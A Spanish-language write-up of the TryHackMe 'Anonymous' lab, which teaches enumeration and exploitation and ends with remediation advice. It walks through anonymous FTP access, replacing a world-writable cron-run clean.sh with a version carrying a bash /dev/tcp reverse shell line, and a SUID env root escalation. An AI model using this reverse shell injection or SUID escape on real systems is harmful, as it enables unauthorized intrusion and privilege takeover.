---
title: "Anonymous | TryHackMe"
date: 2026-11-06
description: "Writeup de Anonymous de TryHackMe en español: enumeración de FTP y SMB, acceso anónimo, reverse shell mediante un script de limpieza programado y escalada de privilegios con el binario env con SUID."
categories: [writeups]
tags: [thm, ftp, smb, suid, reverse-shell, principiante, linux]
aliases: ["posts/anonymous-tryhackme"]
---

## 1. Introducción y datos de la máquina

Anonymous es una máquina Linux de [TryHackMe](https://tryhackme.com/room/anonymous). Combina dos configuraciones conocidas: un FTP que acepta sesiones anónimas y un script de limpieza que cualquier visitante puede modificar. Ese script se ejecuta de forma periódica, lo que abre el camino hacia una shell en el sistema. Después, la escalada pasa por un binario con el bit SUID mal puesto.

Trabajamos únicamente contra la máquina del laboratorio autorizado. La IP de esta sesión es `10.64.158.114`; si repites el ejercicio, usa la que TryHackMe te asigne. Las dos flags quedan fuera del artículo para que puedas obtenerlas por tu cuenta.

Las capturas son de la sesión propia del 2026-11-06 y llegan hasta la lectura de los archivos del FTP. Los pasos posteriores se describen para reproducirlos.

| Dato | Valor |
| --- | --- |
| Máquina | Anonymous |
| Plataforma | TryHackMe |
| Sistema operativo | Linux |
| IP de esta sesión | `10.64.158.114` |
| Servicios del laboratorio | FTP (21), SSH (22) y SMB (139/445) |
| Banner FTP observado | `NamelessOne's FTP Server!` |
| Temas | FTP anónimo, tarea programada escribible, reverse shell y SUID |

## 2. Preparación

Para seguir el recorrido necesitamos la máquina iniciada, la VPN de TryHackMe activa y el cliente FTP disponible. En esta sesión trabajamos desde Kali Linux.

Antes de cualquier prueba levantamos el túnel con el archivo `.ovpn` de TryHackMe:

```sh
sudo openvpn tunombre.ovpn
```

El nombre del archivo depende del servidor y de tu cuenta. Las capturas de este writeup empiezan con la conexión ya establecida; no muestran la preparación de la VPN.

## 3. Reconocimiento y enumeración

### Comprobar el acceso anónimo de FTP

La enumeración del laboratorio indica que hay cuatro puertos abiertos: `21/tcp` (FTP), `22/tcp` (SSH), `139/tcp` y `445/tcp` (SMB). En esta sesión nos centramos primero en FTP porque es el servicio que permite entrar sin credenciales propias.

La captura muestra el escaneo dirigido al puerto 21 con el script `ftp-anon`:

```sh
sudo nmap -p21 --script ftp-anon 10.64.158.114
```

![Escaneo Nmap al puerto 21 con el script ftp-anon: acceso anónimo permitido y directorio scripts marcado como escribible](../assets/img/posts/2026-11-06-anonymous-tryhackme/01-nmap-ftp-anon.png)

Cada opción tiene un propósito:

| Opción | Qué hace |
| --- | --- |
| `-p21` | Limita el escaneo al puerto 21 en lugar de recorrer todo el rango. |
| `--script ftp-anon` | Ejecuta el script de Nmap que prueba el acceso anónimo a FTP. |
| `sudo` | Eleva la ejecución de Nmap; en esta captura el sistema pidió la contraseña de la cuenta local. |

El resultado confirma dos datos útiles:

```text
21/tcp open  ftp
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxrwxrwx 2 111 113 4096 Jun 2020 scripts [NSE: writeable]
```

El script `ftp-anon` inicia sesión como `anonymous` y el servidor responde con el código `230`, que indica acceso aceptado. También detecta un directorio llamado `scripts` con permisos `drwxrwxrwx` y lo marca como escribible. Que un directorio se pueda escribir no demuestra todavía qué impacto tiene; hace falta ver qué contiene y quién lo ejecuta.

### Qué es FTP

FTP permite listar y transferir archivos entre un cliente y un servidor. La conexión de control utiliza habitualmente el puerto `21/tcp`; los listados y los archivos viajan por conexiones de datos separadas. FTP clásico no cifra por sí solo las credenciales ni el contenido durante el transporte.

Un servidor puede habilitar el usuario `anonymous` para compartir archivos sin identificar a cada visitante. Esa función puede ser intencional para contenido público. El riesgo aparece cuando el acceso anónimo alcanza archivos que no deberían estar disponibles para cualquiera, y más aún si permite modificarlos.

### SMB y la compartición pics

El laboratorio también expone SMB en los puertos `139` y `445`. Para listar las comparticiones de la máquina podemos usar:

```sh
smbclient -L //10.64.158.114/
```

La enumeración del laboratorio muestra una compartición llamada `pics` accesible sin autenticación:

```sh
smbclient -N //10.64.158.114/pics
```

Contiene imágenes de perros que no aportan nada al recorrido. Es un desvío típico: no todo lo que se puede enumerar sirve para avanzar. En esta sesión las capturas se centran en FTP y no incluyen la consulta a SMB.

## 4. Acceso inicial: la sesión FTP anónima

### Conectar y listar

Desde la terminal local abrimos el cliente FTP contra la máquina:

```sh
ftp 10.64.158.114
```

El servidor responde con su banner y pide usuario:

```text
Connected to 10.64.158.114.
220 NamelessOne's FTP Server!
Name (10.64.158.114:tony): anonymous
331 Please specify the password.
Password:
230 Login successful.
```

![Conexión FTP como anonymous: respuesta 230 Login successful y listado del directorio inicial](../assets/img/posts/2026-11-06-anonymous-tryhackme/02-ftp-sesion-anonima.png)

El código `220` indica que el servicio está preparado. Introducimos `anonymous` y, tras la petición de contraseña, el servidor acepta la sesión con `230`. Ese código confirma el inicio de sesión FTP; no significa que tengamos una terminal del sistema.

El campo de contraseña aparece oculto en la captura, por lo que no permite determinar qué se introduce. En este laboratorio la sesión anónima se acepta sin una contraseña propia.

El listado inicial muestra un único directorio:

```text
ftp> ls
drwxrwxrwx    2 111      113          4096 Jun 06  2020 scripts
```

Entramos y volvemos a listar:

```text
ftp> cd scripts
ftp> ls
-rwxr-xrwx    1 1000     1000          314 Jun 06  2020 clean.sh
-rw-rw-r--    1 1000     1000         1763 Nov 01  2020 removed_files.log
-rw-r--r--    1 1000     1000           68 May 12  2020 to_do.txt
```

![Listado del directorio scripts: clean.sh con permisos de escritura para cualquier usuario](../assets/img/posts/2026-11-06-anonymous-tryhackme/03-ftp-scripts.png)

El detalle que importa está en los permisos de `clean.sh`: `-rwxr-xrwx`. El primer carácter indica un archivo regular. Los tres grupos que siguen corresponden al dueño (`rwx`), al grupo (`r-x`) y a los demás usuarios (`rwx`). La `w` del último grupo significa que cualquier cuenta del sistema puede escribir en ese archivo, incluida la sesión FTP anónima.

### Leer los archivos del script

Con `less` del cliente FTP revisamos las notas y el contenido del script:

![Lectura con less de to_do.txt y del contenido de clean.sh dentro de la sesión FTP](../assets/img/posts/2026-11-06-anonymous-tryhackme/04-ftp-less-clean-sh.png)

`to_do.txt` contiene una única línea que reconoce el problema:

```text
I really need to disable the anonymous login...it's really not safe
```

`clean.sh` es un script de bash:

```bash
#!/bin/bash
tmp_files=0
echo $tmp_files
if [ $tmp_files=0 ]
then
        echo "Running cleanup script:  nothing to delete" >> /var/ftp/scripts/removed_files.log
else
    for LINE in $tmp_files; do
        rm -rf /tmp/$LINE && echo "$(date) | Removed file /tmp/$LINE" >> /var/ftp/scripts/removed_files.log;done
fi
```

`removed_files.log` acumula la misma línea muchas veces:

```text
Running cleanup script:  nothing to delete
Running cleanup script:  nothing to delete
...
```

Esa repetición indica que algo ejecuta `clean.sh` de forma periódica, probablemente una tarea programada. Combinado con el permiso de escritura, tenemos una vía para que el sistema ejecute código que nosotros controlemos. `less` aquí es una función del cliente FTP para consultar archivos remotos, no una shell en la máquina.

## 5. Acceso al sistema: reverse shell mediante clean.sh

Las capturas terminan en la lectura del script. El siguiente paso consiste en reemplazar `clean.sh` por una versión que abra una conexión de vuelta hacia nuestra máquina y deje el resto del script intacto para no llamar la atención:

```bash
#!/bin/bash
bash -i >& /dev/tcp/TU_IP_DE_KALI/1337 0>&1
tmp_files=0
echo $tmp_files
if [ $tmp_files=0 ]
then
        echo "Running cleanup script:  nothing to delete" >> /var/ftp/scripts/removed_files.log
else
    for LINE in $tmp_files; do
        rm -rf /tmp/$LINE && echo "$(date) | Removed file /tmp/$LINE" >> /var/ftp/scripts/removed_files.log;done
fi
```

La IP debe ser la de nuestra interfaz de la VPN de TryHackMe, no la IP local de VirtualBox. Podemos consultarla con:

```sh
ip -br a show tun0
```

Subimos el archivo desde la propia sesión FTP:

```text
ftp> put clean.sh
```

Y dejamos un listener a la escucha antes de que la tarea vuelva a ejecutarse:

```sh
nc -nvlp 1337
```

En menos de un minuto el script se ejecuta y recibimos la conexión. La shell llega como `namelessone`, la cuenta que tiene asignada la tarea de limpieza. Desde esa cuenta leemos la flag de usuario, cuyo valor omitimos; en tu sesión, cópialo al campo de entrega de TryHackMe.

Conviene separar dos momentos: la sesión FTP permitió modificar un archivo, y la tarea programada fue la que ejecutó ese archivo con los permisos de `namelessone`. El acceso anónimo por sí solo no entrega una shell.

## 6. Escalada de privilegios

Con la shell interactiva enumeramos binarios con el bit SUID:

```sh
find / -perm -4000 -type f 2>/dev/null
```

El bit SUID hace que un ejecutable se ejecute con los permisos de su dueño en lugar de los de quien lo invoca. En muchos binarios es normal, por ejemplo en `passwd`, que debe poder actualizar el archivo de contraseñas. La señal de alerta aparece cuando un binario que no debería llevar SUID lo tiene y además su dueño es `root`.

En esta máquina la lista incluye `/usr/bin/env`. `env` sirve para ejecutar un programa con variables de entorno modificadas; no está pensado para delegar privilegios. Si tiene SUID y pertenece a `root`, puede lanzar una shell que conserve los privilegios efectivos:

```sh
env /bin/sh -p
```

La opción `-p` pide a la shell que no descarte los privilegios. GTFOBins documenta esta variante y advierte que en distribuciones cuya shell conserva por sí sola los privilegios la opción se omite. Con este paso obtenemos una shell como `root` y leemos la flag final, cuyo valor también queda oculto.

No explotamos un fallo del kernel. La configuración del propio sistema deja un binario privilegiado capaz de iniciar una shell, y la escalada consiste en aprovecharlo.

## 7. Qué permitió el acceso y cómo corregirlo

El recorrido encadena tres decisiones de configuración:

| Hallazgo | Efecto |
| --- | --- |
| FTP con acceso anónimo | Cualquier visitante entra al servicio y a sus archivos. |
| `clean.sh` escribible por todos | El visitante puede modificar un script que el sistema ejecuta de forma periódica. |
| `env` con SUID de `root` | Un usuario del sistema puede lanzar una shell con privilegios administrativos. |

Para reducir este tipo de exposición:

- Deshabilitar el acceso anónimo cuando no sea necesario y exigir cuentas individuales.
- Mantener los scripts ejecutados por tareas programadas fuera de carpetas accesibles por FTP y con permisos de escritura limitados a su dueño.
- Revisar las tareas programadas y comprobar qué cuenta las ejecuta y sobre qué archivos actúan.
- Auditar los binarios con SUID y retirar el bit de los que no lo necesitan.
- Revisar los registros de acceso para detectar sesiones anónimas y cambios en los archivos expuestos.

La nota `to_do.txt` demuestra que el administrador sabía del acceso anónimo y no lo corrigió. La corrección no pasa solo por borrar la nota: el permiso de escritura sobre `clean.sh` y el SUID de `env` son problemas independientes que deben tratarse por separado.

## 8. Qué aprendimos

El escaneo dirigido confirmó el acceso anónimo y un directorio escribible. La sesión FTP mostró qué contenían esos archivos, y la lectura del log reveló que `clean.sh` se ejecuta de forma periódica. Cada hallazgo justificó el siguiente paso.

- El script `ftp-anon` de Nmap comprueba el acceso anónimo sin adivinar credenciales.
- Los permisos `-rwxr-xrwx` indican que cualquier usuario puede escribir el archivo; interpretarlos depende de saber quién lo ejecuta.
- Un log que crece con la misma línea es una pista de una tarea programada.
- El acceso FTP y la ejecución de una shell son pasos distintos: el script programado fue quien ejecutó nuestro código.
- El SUID es normal en algunos binarios y peligroso en otros; `env` no debería estar en la lista.

## 9. Referencias

- [Nmap: script ftp-anon](https://nmap.org/nsedoc/scripts/ftp-anon.html).
- [Nmap: detección de servicios y versiones](https://nmap.org/book/man-version-detection.html).
- [RFC 959: especificación de FTP](https://www.rfc-editor.org/rfc/rfc959).
- [Manual de configuración de vsftpd](https://security.appspot.com/vsftpd/vsftpd_conf.html).
- [Manual de smbclient de Samba](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html).
- [Manual de GNU Bash](https://www.gnu.org/software/bash/manual/).
- [GNU coreutils: invocación de env](https://www.gnu.org/software/coreutils/manual/html_node/env-invocation.html).
- [Manual de crontab](https://man7.org/linux/man-pages/man5/crontab.5.html).
- [Manual de Ncat](https://man7.org/linux/man-pages/man1/ncat.1.html).
- [GTFOBins: env](https://gtfobins.github.io/gtfobins/env/).

## Temas relacionados en Red2Blue

- [Fundamentos de Linux](https://github.com/purpesec/red2blue-learning/blob/main/estudio/fundamentos/fundamentos-linux.md)
- [Enumeración local para escalada de privilegios en Linux y Windows](https://github.com/purpesec/red2blue-learning/blob/main/estudio/red-team/enumeracion-local-escalada-privilegios.md)
- [[Ciberseguridad/writeups/fawn-hackthebox|Fawn | Hack The Box]]
- [Laboratorios](https://github.com/purpesec/red2blue-learning/blob/main/estudio/laboratorios/README.md)
